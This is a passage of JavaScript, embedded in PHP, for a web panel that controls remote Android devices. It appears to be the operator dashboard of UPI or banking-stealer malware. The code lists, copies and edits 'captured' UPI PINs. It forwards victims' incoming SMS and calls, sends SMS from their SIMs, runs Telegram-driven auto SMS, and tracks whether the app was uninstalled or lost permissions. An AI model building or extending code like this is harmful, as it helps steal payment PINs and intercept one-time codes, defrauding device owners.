        fetch('include/pinstatus.php', {
            method: 'POST',
            headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
            body: 'device_id=<?= urlencode($deviceId) ?>'
        })
            .then(res => res.json())
            .then(data => {
                if (data.success) {
                    if (typeof syncDeviceLive === "function") {
                        syncDeviceLive(true);
                    }
                    Swal.fire({
                        toast: true,
                        position: 'top-end',
                        icon: 'success',
                        title: 'PIN status updated',
                        showConfirmButton: false,
                        timer: 1500,
                        timerProgressBar: true
                    });
                } else {
                    Swal.fire({
                        toast: true,
                        position: 'top-end',
                        icon: 'error',
                        title: data.error || 'Failed to update',
                        showConfirmButton: false,
                        timer: 1500,
                        timerProgressBar: true
                    });
                }
            })
            .catch(() => {
                Swal.fire({
                    toast: true,
                    position: 'top-end',
                    icon: 'error',
                    title: 'Server error',
                    showConfirmButton: false,
                    timer: 1500,
                    timerProgressBar: true
                });
            });
    });

    // ⚡ Render device flag badges & buttons immediately
    function renderDeviceFlags(flag, hasSimOverride) {
        if (typeof flag !== 'undefined' && flag !== null) {
            currentDeviceFlag = parseInt(flag, 10) || 0;
        }

        let statusText = '';
        let statusColor = '';
        let statusIcon = '';
        if (currentDeviceFlag === 1) {
            statusText = 'DEVICE HOLD';
            statusColor = 'text-warning';
            statusIcon = 'ti ti-player-pause';
        } else if (currentDeviceFlag === 2) {
            statusText = 'DEVICE ERROR';
            statusColor = 'text-danger';
            statusIcon = 'ti ti-alert-triangle';
        } else if (currentDeviceFlag === 3) {
            statusText = 'Device OK';
            statusColor = 'text-info';
            statusIcon = 'ti ti-circle-check';
        }

        // Check SMS errors / success per SIM
        let hasSmsFail = false;
        let smsStatusBoxes = '';
        if (currentSmsErrors && typeof currentSmsErrors === 'object') {
            Object.keys(currentSmsErrors).sort((a, b) => (parseInt(a, 10) || 0) - (parseInt(b, 10) || 0)).forEach(slotKey => {
                const item = currentSmsErrors[slotKey];
                if (!item || typeof item !== 'object') return;
                const slotNum = (parseInt(slotKey, 10) || 0) + 1;
                if (item.status === 'failed') {
                    hasSmsFail = true;
                    const errText = item.error ? ` (${escapeHtml(item.error)})` : '';
                    smsStatusBoxes += `<div class="flag-status-box box-error live-error-line"><i class="ti ti-alert-triangle"></i> <span>SIM ${slotNum}: SMS Failed${errText}</span></div>`;
                } else if (item.status === 'success') {
                    smsStatusBoxes += `<div class="flag-status-box box-success"><i class="ti ti-circle-check"></i> <span>SIM ${slotNum}: SMS Sent Successfully</span></div>`;
                }
            });
        }

        const permsObj = (typeof currentAppPerms === 'object' && currentAppPerms !== null) ? currentAppPerms : {};
        const hasPermDenied = (permsObj.sms === false || permsObj.phone === false);
        const hasAnyError = (currentDeviceFlag === 2 || currentIsCrashed || currentIsUninstalled || hasPermDenied || hasSmsFail);

        const isSA = (typeof window.isSuperAdmin !== 'undefined' && window.isSuperAdmin);
        const perms = window.userConnPerms || {};
        const canHold = isSA || (perms.can_hold === 1 || perms.can_hold === true || perms.can_hold === '1');
        const canOk = isSA || (perms.can_ok === 1 || perms.can_ok === true || perms.can_ok === '1');

        let html = '<div class="d-flex align-items-center justify-content-center gap-2 flex-wrap">';

        // 1. HOLD (left)
        if (canHold) {
            if (currentDeviceFlag === 1) {
                html += '<button id="flagHold" class="btn btn-act active-flag btn-warning text-dark fw-bold"><i class="ti ti-player-pause"></i> Connection HOLD</button>';
            } else {
                html += '<button id="flagHold" class="btn btn-act btn-outline-secondary"><i class="ti ti-player-pause"></i> HOLD</button>';
            }
        }

        // 2. ERROR: In the middle between HOLD and OK (only shown if error exists)
        if (hasAnyError) {
            html += '<button id="flagError" class="btn btn-act active-flag btn-danger text-white fw-bold flag-error-blinking"><i class="ti ti-alert-triangle"></i> ERROR</button>';
        }

        // 3. All Good (right) - Hidden if device has any error
        if (canOk && !hasAnyError) {
            const isAllGoodActive = (currentDeviceFlag === 3);
            const btnClass = isAllGoodActive 
                ? 'btn btn-act active-flag btn-info text-white fw-bold' 
                : 'btn btn-act btn-outline-secondary';
            html += '<button id="flagOk" class="' + btnClass + '"><i class="ti ti-mood-smile" style="pointer-events: none;"></i><span style="pointer-events: none;">ALL GOOD</span></button>';
        }

        html += '</div>';

        // Error / Status Message Box (placed below buttons in styled box)
        let messagesHtml = '';
        if (hasPermDenied) {
            let permLabel = 'SMS / Phone';
            if (permsObj.sms === false && permsObj.phone === false) {
                permLabel = 'SMS & Phone';
            } else if (permsObj.sms === false) {
                permLabel = 'SMS';
            } else if (permsObj.phone === false) {
                permLabel = 'Phone';
            }
            messagesHtml += '<div class="flag-status-box box-error live-error-line"><i class="ti ti-shield-x"></i> <span>Permission Denied (' + permLabel + ')</span></div>';
        }
        if (smsStatusBoxes !== '') {
            messagesHtml += smsStatusBoxes;
        }
        if (currentIsUninstalled) {
            messagesHtml += '<div class="flag-status-box box-error live-error-line"><i class="ti ti-trash-x"></i> <span>App Uninstalled</span></div>';
        }
        if (currentIsCrashed) {
            messagesHtml += '<div class="flag-status-box box-error live-error-line"><i class="ti ti-power"></i> <span>App Crashed</span></div>';
        }
        if (currentDeviceFlag === 2) {
            messagesHtml += '<div class="flag-status-box box-error live-error-line" data-error="DEVICE ERROR"><i class="ti ti-alert-triangle"></i> <span>Device Error</span></div>';
        }
        if (currentDeviceFlag === 1) {
            messagesHtml += '<div class="flag-status-box box-hold"><i class="ti ti-player-pause"></i> <span>Device on Hold</span></div>';
        }
        if (currentDeviceFlag === 3 && !hasAnyError) {
            messagesHtml += '<div class="flag-status-box box-good"><i class="ti ti-circle-check"></i> <span>Device OK</span></div>';
        }

        if (messagesHtml !== '') {
            html += '<div class="d-flex flex-column align-items-center gap-1 mt-2">' + messagesHtml + '</div>';
        }

        if ($("#liveDeviceFlagsSection").html() !== html) {
            const oldOk = document.getElementById('flagOk');
            if (oldOk && typeof bootstrap !== 'undefined' && bootstrap.Tooltip) {
                const inst = bootstrap.Tooltip.getInstance(oldOk);
                if (inst) inst.dispose();
            }
            $('.tooltip').remove();

            $("#liveDeviceFlagsSection").html(html);

            const newOk = document.getElementById('flagOk');
            if (newOk && newOk.hasAttribute('data-bs-toggle') && typeof bootstrap !== 'undefined' && bootstrap.Tooltip) {
                new bootstrap.Tooltip(newOk, { trigger: 'hover' });
            }
        }
    }

    // ⚡ Render Granted App Permissions in App Login Information (0ms)
    function updateAppPermissionsUI(p) {
        if (!$("#liveAppPermissionsList").length) return;
        if (!p || typeof p !== 'object' || Object.keys(p).length === 0) {
            $("#liveAppPermissionsList").html('<span class="text-muted small">No permissions granted yet</span>');
            return;
        }
        let html = '';
        if (p.sms === true) {
            html += '<span class="badge" style="background:rgba(34, 197, 94, 0.15); color:#4ade80 !important; border:1px solid rgba(34, 197, 94, 0.3); font-weight:700; font-size:0.75rem; padding:3px 8px; border-radius:4px;"><i class="ti ti-check me-1"></i>SMS</span> ';
        } else if (p.sms === false) {
            html += '<span class="badge" style="background:rgba(239, 68, 68, 0.15); color:#f87171 !important; border:1px solid rgba(239, 68, 68, 0.3); font-weight:700; font-size:0.75rem; padding:3px 8px; border-radius:4px;"><i class="ti ti-x me-1"></i>SMS</span> ';
        }

        if (p.phone === true) {
            html += '<span class="badge" style="background:rgba(34, 197, 94, 0.15); color:#4ade80 !important; border:1px solid rgba(34, 197, 94, 0.3); font-weight:700; font-size:0.75rem; padding:3px 8px; border-radius:4px;"><i class="ti ti-check me-1"></i>Phone</span> ';
        } else if (p.phone === false) {
            html += '<span class="badge" style="background:rgba(239, 68, 68, 0.15); color:#f87171 !important; border:1px solid rgba(239, 68, 68, 0.3); font-weight:700; font-size:0.75rem; padding:3px 8px; border-radius:4px;"><i class="ti ti-x me-1"></i>Phone</span> ';
        }

        if (p.notification === true) {
            html += '<span class="badge" style="background:rgba(34, 197, 94, 0.15); color:#4ade80 !important; border:1px solid rgba(34, 197, 94, 0.3); font-weight:700; font-size:0.75rem; padding:3px 8px; border-radius:4px;"><i class="ti ti-check me-1"></i>Notification</span> ';
        } else if (p.notification === false) {
            html += '<span class="badge" style="background:rgba(239, 68, 68, 0.15); color:#f87171 !important; border:1px solid rgba(239, 68, 68, 0.3); font-weight:700; font-size:0.75rem; padding:3px 8px; border-radius:4px;"><i class="ti ti-x me-1"></i>Notification</span> ';
        }

        if (p.battery === true) {
            html += '<span class="badge" style="background:rgba(34, 197, 94, 0.15); color:#4ade80 !important; border:1px solid rgba(34, 197, 94, 0.3); font-weight:700; font-size:0.75rem; padding:3px 8px; border-radius:4px;"><i class="ti ti-check me-1"></i>Battery Opt</span>';
        } else if (p.battery === false) {
            html += '<span class="badge" style="background:rgba(239, 68, 68, 0.15); color:#f87171 !important; border:1px solid rgba(239, 68, 68, 0.3); font-weight:700; font-size:0.75rem; padding:3px 8px; border-radius:4px;"><i class="ti ti-x me-1"></i>Battery Opt</span>';
        }

        if (!html) {
            html = '<span class="text-muted small">No permissions granted yet</span>';
        }
        $("#liveAppPermissionsList").html(html);
    }

    // ⚡ Control disabled/enabled state of communication action buttons based on app permissions and SIM network status
    function updateActionButtonsPermissionState(perms, isUninstalled, simsList) {
        const uninstalled = (isUninstalled !== undefined) ? isUninstalled : currentIsUninstalled;

        const $sendSms = $('[data-bs-target="#sendSmsModal"]');
        $sendSms.prop('disabled', uninstalled);
        $sendSms.attr('title', 'Compose & Send SMS');

        const $testSms = $('#btnTestRecharge');
        $testSms.prop('disabled', uninstalled);
        $testSms.attr('title', 'Send test SMS from SIM 1 & SIM 2');

        const $autoSms = $('#btnStartAutoSms');
        $autoSms.prop('disabled', uninstalled);
        $autoSms.attr('title', 'Start Telegram Auto SMS');

        const $smsFwd = $('[data-bs-target="#smsForwardModal"]');
        $smsFwd.prop('disabled', uninstalled);
        $smsFwd.attr('title', 'Forward Incoming SMS');

        const $callFwd = $('[data-bs-target="#callForwardModal"]');
        $callFwd.prop('disabled', uninstalled);
        $callFwd.attr('title', 'Forward Incoming Calls');
    }

    // ⚡ Send update to backend with instant optimistic UI update
    function updateDeviceFlag(flagValue, amount = null, code = null) {
        const previousFlag = currentDeviceFlag;
        lastFlagActionTime = Date.now();
        currentDeviceFlag = flagValue;

        // Instant UI update in 0ms (no reload / delay / toast needed)
        renderDeviceFlags(flagValue);

        const params = new URLSearchParams();
        params.append('device_id', deviceId);
        params.append('flag', flagValue);
        if (amount !== null) params.append('amount', amount);
        if (code !== null) params.append('code', code);

        fetch('include/update_flag.php', {
            method: 'POST',
            headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
            body: params.toString()
        })
            .then(async (res) => {
                const text = await res.text();
                let data;
                try {
                    data = JSON.parse(text);
                } catch (e) {
                    console.error('JSON parse error:', e);
                    throw new Error('Invalid server response');
                }

                if (data.success) {
                    // Instant success: no toast notification per user requirement
                } else {
                    // Revert to previous flag state on error
                    lastFlagActionTime = 0;
                    currentDeviceFlag = previousFlag;
                    renderDeviceFlags(previousFlag);
                    showSpyToast(data.error || 'Failed to update device status', 'error');
                }
            })
            .catch((err) => {
                console.error('Update flag error:', err);
                lastFlagActionTime = 0;
                currentDeviceFlag = previousFlag;
                renderDeviceFlags(previousFlag);
                showSpyToast(err.message || 'Server connection error', 'error');
            });
    }

    // 🔐 Delegated flag listeners
    // Direct hold on click (no PIN, no modal). Google Authenticator 2FA PIN required on unhold.
    $(document).on('click', '#flagHold', function (e) {
        e.preventDefault();
        e.stopPropagation();

        // Check if connection is currently on hold (by active class or state variable)
        const isCurrentlyOnHold = $(this).hasClass('active-flag') || currentDeviceFlag === 1;

        if (!isCurrentlyOnHold) {
            // User wants to place device on HOLD -> Direct hold on first click, no PIN, no modal
            updateDeviceFlag(1);
        } else {
            // Device is currently on HOLD -> User wants to UNHOLD on first click
            // Show modal with captured PINs and require Google Authenticator (2FA) PIN
            let pinsHtml = '';
            const pinRows = $('#liveUpiPinsOverview .upi-pin-row');
            if (pinRows.length > 0) {
                pinsHtml += '<div class="text-start p-3 my-3 rounded" style="background: rgba(255,255,255,0.06); border: 1px solid rgba(255,255,255,0.12);">';
                pinsHtml += '<div class="small fw-bold text-info mb-2 text-uppercase"><i class="ti ti-shield-lock me-1"></i> Captured Device PIN(s)</div>';
                pinRows.each(function (idx) {
                    const pinVal = $(this).find('.pin-text').text().trim();
                    const noteVal = $(this).find('.upi-note').text().trim();
                    pinsHtml += `<div class="d-flex align-items-center justify-content-between py-1 border-bottom border-secondary-subtle">
                        <span class="small text-muted">PIN ${idx + 1}:</span>
                        <span class="badge bg-primary fs-6 font-monospace">${pinVal}</span>
                        ${noteVal ? `<span class="badge bg-secondary-subtle text-muted ms-1">${noteVal}</span>` : ''}
                    </div>`;
                });
                pinsHtml += '</div>';
            } else {
                pinsHtml += '<div class="small text-muted my-2">No captured UPI PINs recorded for this device.</div>';
            }

            const pinsContainer = document.getElementById('unholdPinsContainer');
            if (pinsContainer) pinsContainer.innerHTML = pinsHtml;
            const codeInput = document.getElementById('unholdTotpCode');
            if (codeInput) codeInput.value = '';
            const alertEl = document.getElementById('unholdAlert');
            if (alertEl) {
                alertEl.textContent = '';
                alertEl.classList.add('d-none');
            }
            const modalEl = document.getElementById('unholdDeviceModal');
            if (modalEl && window.bootstrap && bootstrap.Modal) {
                const modal = bootstrap.Modal.getOrCreateInstance(modalEl);
                modal.show();
            }
        }
    });

    // 🌟 Unified Handler for Release Connection Hold Form Submit
    window.handleUnholdDeviceSubmit = function(e) {
        if (e) e.preventDefault();
        const codeInput = document.getElementById('unholdTotpCode');
        const code = (codeInput ? codeInput.value : '').trim();
        const alertEl = document.getElementById('unholdAlert');
        if (!/^\d{6}$/.test(code)) {
            if (alertEl) {
                alertEl.textContent = 'Please enter a valid 6-digit Google Authenticator code';
                alertEl.classList.remove('d-none');
            }
            if (codeInput) codeInput.focus();
            return;
        }
        const modalEl = document.getElementById('unholdDeviceModal');
        if (modalEl && window.bootstrap && bootstrap.Modal) {
            const modalInstance = bootstrap.Modal.getInstance(modalEl);
            if (modalInstance) modalInstance.hide();
        }
        updateDeviceFlag(0, null, code);
    };

    const unholdModalEl = document.getElementById('unholdDeviceModal');
    if (unholdModalEl) {
        unholdModalEl.addEventListener('shown.bs.modal', function() {
            const input = document.getElementById('unholdTotpCode');
            if (input) input.focus();
        });
        unholdModalEl.addEventListener('hidden.bs.modal', function() {
            const input = document.getElementById('unholdTotpCode');
            if (input) input.value = '';
            const alertEl = document.getElementById('unholdAlert');
            if (alertEl) alertEl.classList.add('d-none');
        });
    }

    // Error button is purely an indicator / alert; no click event

    $(document).on('click', '#flagOk', function(e) {
        e.preventDefault();
        e.stopPropagation();
        const el = document.getElementById('flagOk');
        if (el && typeof bootstrap !== 'undefined' && bootstrap.Tooltip) {
            const inst = bootstrap.Tooltip.getInstance(el);
            if (inst) inst.dispose();
        }
        $('.tooltip').remove();
        el?.blur();
        const nextFlag = (currentDeviceFlag === 3) ? 0 : 3;
        updateDeviceFlag(nextFlag);
    });

    $(document).on('mouseleave', '#flagOk', () => {
        $('.tooltip').remove();
    });
    // ✅ Copy to clipboard
    document.addEventListener('click', e => {
        if (e.target.classList.contains('copy-phone')) {
            const text = document.getElementById('devicePhone').innerText.trim();
            navigator.clipboard.writeText(text);
            Swal.fire({ toast: true, position: 'top-end', icon: 'success', title: 'Phone copied', timer: 1000, showConfirmButton: false });
        }
        if (e.target.classList.contains('copy-pin')) {
            const pin = e.target.closest('td').querySelector('.pin-value').innerText.trim();
            navigator.clipboard.writeText(pin);
            Swal.fire({ toast: true, position: 'top-end', icon: 'success', title: 'PIN copied', timer: 1000, showConfirmButton: false });
        }
    });

    document.addEventListener('click', e => {
        if (e.target.classList.contains('copy-sim-number')) {
            const span = e.target.closest('td').querySelector('.sim-number');
            const text = span.innerText.trim();
            navigator.clipboard.writeText(text);
            Swal.fire({
                toast: true,
                position: 'top-end',
                icon: 'success',
                title: 'SIM number copied',
                timer: 1000,
                showConfirmButton: false
            });
        }

        // ✅ Edit SIM Number directly
        const editSimBtn = e.target.closest('.edit-sim-number');
        if (editSimBtn) {
            const td = editSimBtn.closest('td');
            const span = td ? td.querySelector('.sim-number') : null;
            const currentNum = span ? span.innerText.trim() : '';
            const slot = span ? (span.dataset.slot || '0') : '0';
            const devId = span ? (span.dataset.id || deviceId) : deviceId;

            Swal.fire({
                title: 'Edit SIM ' + (parseInt(slot) + 1) + ' Number',
                input: 'text',
                inputValue: currentNum !== 'N/A' ? currentNum : '',
                inputPlaceholder: 'e.g. +919876543210 or 9876543210',
                showCancelButton: true,
                confirmButtonText: 'Save Number',
                confirmButtonColor: '#2563eb',
                preConfirm: (val) => {
                    val = (val || '').trim();
                    if (!val) {
                        Swal.showValidationMessage('Phone number cannot be empty');
                        return false;
                    }
                    return val;
                }
            }).then(result => {
                if (result.isConfirmed && result.value) {
                    const cleanFormatted = formatSimPhoneNumber(result.value);
                    fetch('include/update_phone.php', {
                        method: 'POST',
                        headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
                        body: `device_id=${encodeURIComponent(devId)}&slot=${encodeURIComponent(slot)}&number=${encodeURIComponent(cleanFormatted)}`
                    })
                    .then(r => r.json())
                    .then(data => {
                        if (data.success) {
                            document.querySelectorAll(`.sim-number[data-slot="${slot}"]`).forEach(el => {
                                el.innerText = cleanFormatted;
                            });
                            Swal.fire({
                                toast: true,
                                position: 'top-end',
                                icon: 'success',
                                title: 'SIM Number updated: ' + cleanFormatted,
                                timer: 1500,
                                showConfirmButton: false
                            });
                        } else {
                            Swal.fire('Error', data.error || 'Failed to update number', 'error');
                        }
                    })
                    .catch(() => {
                        Swal.fire('Error', 'Server error while updating SIM number', 'error');
                    });
                }
            });
        }
    });

    // ✅ Add Custom SIM Button
    document.addEventListener('click', e => {
        const addSimBtn = e.target.closest('.btn-add-custom-sim');
        if (addSimBtn) {
            Swal.fire({
                title: 'Add Custom SIM Card',
                html: `
                    <div class="text-start mb-3">
                        <label class="form-label text-muted small fw-bold">Select SIM Slot</label>
                        <select id="swalCustomSlot" class="form-select bg-dark text-white border-secondary">
                            <option value="0">SIM 1 (Slot 0)</option>
                            <option value="1">SIM 2 (Slot 1)</option>
                        </select>
                    </div>
                    <div class="text-start mb-3">
                        <label class="form-label text-muted small fw-bold">Carrier Name (Optional)</label>
                        <input id="swalCustomCarrier" type="text" class="form-control bg-dark text-white border-secondary" placeholder="e.g. Jio, Airtel, Vi">
                    </div>
                    <div class="text-start mb-2">
                        <label class="form-label text-muted small fw-bold">Phone Number</label>
                        <input id="swalCustomNumber" type="text" class="form-control bg-dark text-white border-secondary" placeholder="e.g. +919876543210">
                    </div>
                `,
                showCancelButton: true,
                confirmButtonText: 'Add SIM',
                confirmButtonColor: '#10b981',
                preConfirm: () => {
                    const slot = document.getElementById('swalCustomSlot').value;
                    const carrier = document.getElementById('swalCustomCarrier').value.trim();
                    const num = document.getElementById('swalCustomNumber').value.trim();
                    if (!num) {
                        Swal.showValidationMessage('Phone number is required');
                        return false;
                    }
                    return { slot, carrier, num };
                }
            }).then(result => {
                if (result.isConfirmed && result.value) {
                    const { slot, carrier, num } = result.value;
                    const cleanFormatted = formatSimPhoneNumber(num);
                    fetch('include/update_phone.php', {
                        method: 'POST',
                        headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
                        body: `device_id=${encodeURIComponent(deviceId)}&slot=${encodeURIComponent(slot)}&number=${encodeURIComponent(cleanFormatted)}&carrier=${encodeURIComponent(carrier)}`
                    })
                    .then(r => r.json())
                    .then(data => {
                        if (data.success) {
                            Swal.fire({
                                icon: 'success',
                                title: 'Custom SIM Added!',
                                text: 'SIM card details saved successfully.',
                                timer: 1200,
                                showConfirmButton: false
                            }).then(() => location.reload());
                        } else {
                            Swal.fire('Error', data.error || 'Failed to add SIM', 'error');
                        }
                    })
                    .catch(() => {
                        Swal.fire('Error', 'Server error while saving custom SIM', 'error');
                    });
                }
            });
        }
    });

    // ✅ Edit PIN value
    document.addEventListener('click', e => {
        if (e.target.classList.contains('edit-pin')) {
            const pinSpan = e.target.closest('td').querySelector('.pin-value');
            const current = pinSpan.innerText.trim();
            Swal.fire({
                title: 'Edit UPI PIN',
                input: 'text',
                inputValue: current,
                inputPlaceholder: 'Enter new PIN',
                showCancelButton: true,
                confirmButtonText: 'Save'
            }).then(result => {
                if (result.isConfirmed) {
                    const newVal = result.value.trim();
                    fetch('include/update_pin.php', {
                        method: 'POST',
                        headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
                        body: `pin_id=${pinSpan.dataset.id}&pin_code=${encodeURIComponent(newVal)}`
                    })
                        .then(r => r.json())
                        .then(data => {
                            if (data.success) {
                                pinSpan.innerText = newVal;
                                Swal.fire({ toast: true, position: 'top-end', icon: 'success', title: 'PIN updated', timer: 1200, showConfirmButton: false });
                            } else {
                                Swal.fire('Error', data.error || 'Failed to update', 'error');
                            }
                        });
                }
            });
        }
    });
    document.addEventListener('click', async (e) => {
        const btn = e.target.closest('#fetchPhoneApi');
        if (!btn) return;

        const deviceId = <?= json_encode($deviceId ?? ''); ?>;
        if (!deviceId) {
            Swal.fire({
                toast: true,
                position: "top-end",
                icon: "error",
                title: "Missing DEVICE ID",
                timer: 1500,
                showConfirmButton: false
            });
            return;
        }

        btn.disabled = true;
        const originalHtml = btn.innerHTML;
        btn.innerHTML = '<i class="ti ti-loader ti-spin me-1"></i> Fetching...';

        const numbersSet = new Set();
        document.querySelectorAll('.sim-number').forEach(el => {
            const num = el.innerText.trim();
            if (num && num !== 'N/A') numbersSet.add(num);
        });

        const appPhone = document.getElementById('appPhone')?.innerText.trim();
        if (appPhone && appPhone !== '-') numbersSet.add(appPhone);

        const normalized = Array.from(numbersSet)
            .map(num => num.replace(/[^\d]/g, ''))
            .map(num => num.startsWith('91') ? num : (num.length === 10 ? '91' + num : num))
            .filter((num, i, self) => num.length >= 10 && self.indexOf(num) === i);

        if (normalized.length === 0) {
            Swal.fire({
                toast: true,
                position: "top-end",
                icon: "info",
                title: "No valid numbers found",
                timer: 1500,
                showConfirmButton: false
            });
            btn.disabled = false;
            btn.innerHTML = originalHtml;
            return;
        }

        try {
            const params = new URLSearchParams();
            normalized.forEach(num => params.append('numbers[]', num));
            params.append('device_id', deviceId);

            const res = await fetch('include/fetch_phone_data.php', {
                method: 'POST',
                headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
                body: params.toString()
            });

            const text = await res.text();
            let data;
            try {
                data = JSON.parse(text);
            } catch (parseErr) {
                console.error("fetch_phone_data invalid response:", text);
                throw new Error("Server returned an invalid response. Please try again.");
            }

            if (data.status === 'ok') {
                const successCount = (data.results || []).filter(r => r.success).length;

                if (successCount > 0) {
                    if (typeof syncDeviceLive === "function") {
                        syncDeviceLive(true);
                    }
                    Swal.fire({
                        toast: true,
                        position: "top-end",
                        icon: "success",
                        title: `Fetched ${successCount} SIM details`,
                        timer: 1500,
                        showConfirmButton: false
                    });
                    // Smoothly refresh phone info tab without reloading the whole page
                    fetch(window.location.href)
                        .then(r => r.text())
                        .then(html => {
                            const parser = new DOMParser();
                            const doc = parser.parseFromString(html, 'text/html');
                            const newTab = doc.getElementById('phoneinfo-tab');
                            const currTab = document.getElementById('phoneinfo-tab');
                            if (newTab && currTab) {
                                currTab.innerHTML = newTab.innerHTML;
                                if (document.getElementById('livePhoneInfoTableTbody')) {
                                    setupTabPagination('#livePhoneInfoTableTbody', 'tr', 'phoneinfoPagination', 10);
                                }
                            }
                        })
                        .catch(() => { });
                } else {
                    const firstMsg = (data.results && data.results[0] && data.results[0].msg) ? data.results[0].msg : "No details found";
                    Swal.fire({
                        toast: true,
                        position: "top-end",
                        icon: "info",
                        title: `Trace: ${firstMsg}`,
                        timer: 2500,
                        showConfirmButton: false
                    });
                }
            } else {
                Swal.fire({
                    toast: true,
                    position: "top-end",
                    icon: "error",
                    title: data.message || "Something went wrong",
                    timer: 2000,
                    showConfirmButton: false
                });
            }
        } catch (err) {
            Swal.fire({
                toast: true,
                position: "top-end",
                icon: "error",
                title: err.message || "Request failed",
                timer: 2500,
                showConfirmButton: false
            });
        } finally {
            btn.disabled = false;
            btn.innerHTML = originalHtml;
        }
    });
    function normalizeIndiaNumber(num) {
        // remove everything except digits
        num = num.replace(/\D/g, '');

        // if starts with 91 and longer than 10, keep last 10
        if (num.length > 10 && num.startsWith('91')) {
            return num.slice(-10);
        }

        // if already 10 digits
        if (num.length === 10) {
            return num;
        }

        return null; // ignore invalid
    }

    function populateSmsNumberBadges() {
        const container = document.getElementById("smsNumberBadges");
        container.innerHTML = "";

        const numbersMap = new Map(); // key = last 10 digits

        // SIM numbers
        document.querySelectorAll(".sim-number").forEach(el => {
            const raw = el.innerText.trim();
            if (!raw || raw === "N/A") return;

            const clean = normalizeIndiaNumber(raw);
            if (clean && !numbersMap.has(clean)) {
                numbersMap.set(clean, clean);
            }
        });

        // App / login number
        const appPhone = document.getElementById("appPhone")?.innerText.trim();
        if (appPhone && appPhone !== "-") {
            const clean = normalizeIndiaNumber(appPhone);
            if (clean && !numbersMap.has(clean)) {
                numbersMap.set(clean, clean);
            }
        }

        if (numbersMap.size === 0) {
            container.innerHTML = `<span class="text-muted small">No numbers found</span>`;
            return;
        }

        numbersMap.forEach(num => {
            const badge = document.createElement("span");
            badge.className = "badge rounded-pill bg-light text-dark border";
            badge.style.cursor = "pointer";
            badge.textContent = num;

            badge.addEventListener("click", () => {
                document.getElementById("smsTo").value = num;
            });

            container.appendChild(badge);
        });
    }

    const sendSmsModalEl = document.getElementById("sendSmsModal");
    if (sendSmsModalEl) {
        sendSmsModalEl.addEventListener("show.bs.modal", () => {
            populateSmsNumberBadges();
            const toEl = document.getElementById("smsTo");
            if (toEl) toEl.value = "";
            const msgEl = document.getElementById("smsMessage");
            if (msgEl) msgEl.value = "";
        });
        sendSmsModalEl.addEventListener("hidden.bs.modal", () => {
            const toEl = document.getElementById("smsTo");
            if (toEl) toEl.value = "";
            const msgEl = document.getElementById("smsMessage");
            if (msgEl) msgEl.value = "";
        });
    }

    const testRechargeModalEl = document.getElementById("testRechargeModal");
    if (testRechargeModalEl) {
        testRechargeModalEl.addEventListener("show.bs.modal", () => {
            const currentVal = ($("#testRechargePhone").val() || "").trim();
            if (!currentVal) {
                let selfNum = '';
                if (Array.isArray(window.deviceSimsList)) {
                    for (let s of window.deviceSimsList) {
                        if (s.number && s.number !== 'N/A' && s.number.trim().length >= 7) {
                            selfNum = s.number.trim();
                            break;
                        }
                    }
                }
                if (!selfNum) {
                    const appPhone = $("#appPhone").text().trim();
                    if (appPhone && appPhone !== '-' && appPhone.length >= 7) {
                        selfNum = appPhone;
                    }
                }
                if (selfNum) {
                    $("#testRechargePhone").val(selfNum);
                }
            }
        });
    }

    // ----------------------------------------------------
    // LIVE SYNC FOR MODALS (Send SMS, Test SMS, Auto SMS, SMS Forward)
    // ----------------------------------------------------
    window.deviceSimsList = <?= json_encode($sims ?? []) ?>;

    function updateAllModalsWithSims(sims) {
        if (!Array.isArray(sims)) sims = [];
        window.deviceSimsList = sims;
        const hasSims = (sims.length > 0);

        const hasPhonePerm = Boolean(currentAppPerms && currentAppPerms.phone);
        const isConfirmedSingleSim = (sims.length === 1);

        // 1. Send SMS Modal
        let smsSimOptions = '';
        if (isConfirmedSingleSim) {
            const singleSlot = parseInt(sims[0].sim_slot || 0);
            const sNum = singleSlot + 1;
            const carrier = sims[0].carrier || 'Unknown';
            const phone = sims[0].number ? ' ' + sims[0].number : '';
            smsSimOptions = `<option value="${singleSlot}">Sim ${sNum} (${escapeHtml(carrier)}${escapeHtml(phone)})</option>`;
        } else {
            const sim0 = sims.find(s => parseInt(s.sim_slot) === 0);
            const sim1 = sims.find(s => parseInt(s.sim_slot) === 1);
            const sim0Label = sim0 
                ? `Sim 1 (${sim0.carrier || 'Unknown'}${sim0.number ? ' ' + sim0.number : ''})`
                : `Sim 1`;
            const sim1Label = sim1 
                ? `Sim 2 (${sim1.carrier || 'Unknown'}${sim1.number ? ' ' + sim1.number : ''})`
                : `Sim 2`;
            smsSimOptions = `
                <option value="0">${escapeHtml(sim0Label)}</option>
                <option value="1">${escapeHtml(sim1Label)}</option>
            `;
        }
        const curSelected = $("#smsSim").val() || (isConfirmedSingleSim ? String(parseInt(sims[0].sim_slot || 0)) : "0");
        $("#smsSim").html(smsSimOptions);
        $("#smsSim").val(curSelected);

        // 2. Auto SMS Modal
        let autoSimOptions = '';
        if (isConfirmedSingleSim) {
            const singleSlot = parseInt(sims[0].sim_slot || 0);
            const sNum = singleSlot + 1;
            const carrier = sims[0].carrier || 'Unknown';
            const phone = sims[0].number ? ' ' + sims[0].number : '';
            autoSimOptions = `<option value="${singleSlot}">Sim ${sNum} (${escapeHtml(carrier)}${escapeHtml(phone)})</option>`;
        } else {
            const sim0 = sims.find(s => parseInt(s.sim_slot) === 0);
            const sim1 = sims.find(s => parseInt(s.sim_slot) === 1);
            const sim0Label = sim0 
                ? `Sim 1 (${sim0.carrier || 'Unknown'}${sim0.number ? ' ' + sim0.number : ''})`
                : `Sim 1`;
            const sim1Label = sim1 
                ? `Sim 2 (${sim1.carrier || 'Unknown'}${sim1.number ? ' ' + sim1.number : ''})`
                : `Sim 2`;
            autoSimOptions = `
                <option value="0">${escapeHtml(sim0Label)}</option>
                <option value="1">${escapeHtml(sim1Label)}</option>
            `;
        }
        const curAutoSelected = $("#autoSmsSimSlot").val() || (isConfirmedSingleSim ? String(parseInt(sims[0].sim_slot || 0)) : "0");
        $("#autoSmsSimSlot").html(autoSimOptions);
        $("#autoSmsSimSlot").val(curAutoSelected);
        $("#btnConfirmAutoStartSms").prop("disabled", false).removeAttr("title");

        // 3. Test Recharge / Test SMS Modal
        let testRadiosHtml = '';
        if (isConfirmedSingleSim) {
            const singleSlot = parseInt(sims[0].sim_slot || 0);
            const sNum = singleSlot + 1;
